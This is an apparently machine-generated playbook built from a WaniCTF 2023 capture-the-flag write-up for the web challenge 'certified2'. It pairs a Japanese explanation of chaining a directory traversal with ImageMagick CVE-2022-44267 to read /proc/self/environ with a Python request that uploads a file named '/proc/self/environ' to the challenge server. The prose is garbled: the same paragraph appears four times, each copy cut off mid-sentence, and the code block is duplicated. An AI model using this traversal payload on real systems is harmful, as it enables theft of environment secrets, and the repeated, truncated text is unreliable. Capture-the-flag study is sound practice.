# certified2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6B89F4DCBA26B96A`
> Repository: wani-hackase/wanictf2023-writeup
> Original path: web/certified2/README.md
> Source: https://github.com/wani-hackase/wanictf2023-writeup/blob/39978054d5e1d7682d79daf8da2ffa1b2cf059cb/web/certified2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Unknown
**Difficulty:** 

## Description

English follows Japanese. 一般に、現在のプロセスが起動された際の環境変数は/proc/self/environから読み出すことができます。しかしこの問題では、certified1と同様にCVE-2022-44267を使って/proc/self/environを読み出そうとすると中身が空になってしまいます。 この現象の原因は、/proc/self/environの見かけ上のファイルサイズが0バイトであることにあります。ImageMagickはファイルを読み込む際にlseek(2)をSEEK_ENDで呼び出し、得られたファイルサイズの分だけmmap(2)を使って読み出します（ImageMagickのソースコードを読むかstraceを使うとわかります）。procfsはこの操作に対してファイルサイズを0バイトと報告するため、ImageMagickはこのファイルの中身を読み出すことができません。 linux - How does /proc/* work? - Super User さて、実はこのアプリケーションにはディレクトリトラバーサルの脆弱性があり、任意のファイルをImageMagickの入力用一時ファイル（Docker環境であれば/data//input）にコピーすることができます。これを組み合わせることで、/proc/self/environの内容を/data//inputにコピーし、CVE-2022-44267を使って内容を取得できます。 ディレクトリトラバーサルの脆弱性について詳しく見ていきましょう。POST /createを処理するhandle_

## Concept

English follows Japanese. 一般に、現在のプロセスが起動された際の環境変数は/proc/self/environから読み出すことができます。しかしこの問題では、certified1と同様にCVE-2022-44267を使って/proc/self/environを読み出そうとすると中身が空になってしまいます。 この現象の原因は、/proc/self/environの見かけ上のファイルサイズが0バイトであることにあります。ImageMagickはファイルを読み込む際にlseek(2)をSEEK_ENDで呼び出し、得られたファイルサイズの分だけmmap(2)を使って読み出します（ImageMagickのソースコードを読むかstraceを使うとわかります）。procfsはこの操作に対してファイルサイズを0バイトと報告するため、ImageMagickはこのファイルの中身を読み出すことができません。 linux - How does /proc/* work? - Super User さて、実はこのアプリケーションにはディレクトリトラバーサルの脆弱性があり、任意のファイルをImageMagickの入力用一時ファイル（Docker環境であれば/data//input）にコピーすることができます。これを組み合わせることで、/proc/self/environの内容を/data//inputにコピーし、CVE-2022-44267を使って内容を取得できます。 ディレクトリトラバーサルの脆弱性について詳しく見ていきましょう。POST /createを処理するhandle_

## Objective

Reproduce the documented solution for certified2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 解法
- 解法 (command 2)

## Tools

python, file, strace, docker

## Phases

### analysis: 解法

English follows Japanese. 一般に、現在のプロセスが起動された際の環境変数は/proc/self/environから読み出すことができます。しかしこの問題では、certified1と同様にCVE-2022-44267を使って/proc/self/environを読み出そうとすると中身が空になってしまいます。 この現象の原因は、/proc/self/environの見かけ上のファイルサイズが0バイトであることにあります。ImageMagickはファイルを読み込む際にlseek(2)をSEEK_ENDで呼び出し、得られたファイルサイズの分だけmmap(2)を使って読み出します（ImageMagickのソースコードを読むかstraceを使うとわかります）。procfsはこの操作に対してファイルサイズを0バイトと報告するため、ImageMagickはこのファイルの中身を読み出すことができません。 linux - How does /proc/* work? - Super User さて、実はこのアプリケーションにはディレクトリトラバーサルの脆弱性があり、任意のファイル

```python
import requests

origin = 'https://certified-web.wanictf.org'

res = requests.post(
    f"{origin}/create",
    headers={"content-type": 'multipart/form-data;boundary="boundary"'},
    data='--boundary\r\nContent-Disposition: form-data; name="file"; filename="/proc/self/environ"\r\nContent-Type: text/plain\r\n\r\n\r\n--boundary',
    timeout=3,
)

print(res.text) # ... image processing failed on ./data/: ...
```

### analysis: 解法 (command 2)

English follows Japanese. 一般に、現在のプロセスが起動された際の環境変数は/proc/self/environから読み出すことができます。しかしこの問題では、certified1と同様にCVE-2022-44267を使って/proc/self/environを読み出そうとすると中身が空になってしまいます。 この現象の原因は、/proc/self/environの見かけ上のファイルサイズが0バイトであることにあります。ImageMagickはファイルを読み込む際にlseek(2)をSEEK_ENDで呼び出し、得られたファイルサイズの分だけmmap(2)を使って読み出します（ImageMagickのソースコードを読むかstraceを使うとわかります）。procfsはこの操作に対してファイルサイズを0バイトと報告するため、ImageMagickはこのファイルの中身を読み出すことができません。 linux - How does /proc/* work? - Super User さて、実はこのアプリケーションにはディレクトリトラバーサルの脆弱性があり、任意のファイル

```python
import requests

origin = 'https://certified-web.wanictf.org'

res = requests.post(
    f"{origin}/create",
    headers={"content-type": 'multipart/form-data;boundary="boundary"'},
    data='--boundary\r\nContent-Disposition: form-data; name="file"; filename="/proc/self/environ"\r\nContent-Type: text/plain\r\n\r\n\r\n--boundary',
    timeout=3,
)

print(res.text) # ... image processing failed on ./data/: ...
```

## Source

- Repository: `wani-hackase/wanictf2023-writeup`
- Path: `web/certified2/README.md`
- Commit: `39978054d5e1d7682d79daf8da2ffa1b2cf059cb`
- URL: https://github.com/wani-hackase/wanictf2023-writeup/blob/39978054d5e1d7682d79daf8da2ffa1b2cf059cb/web/certified2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
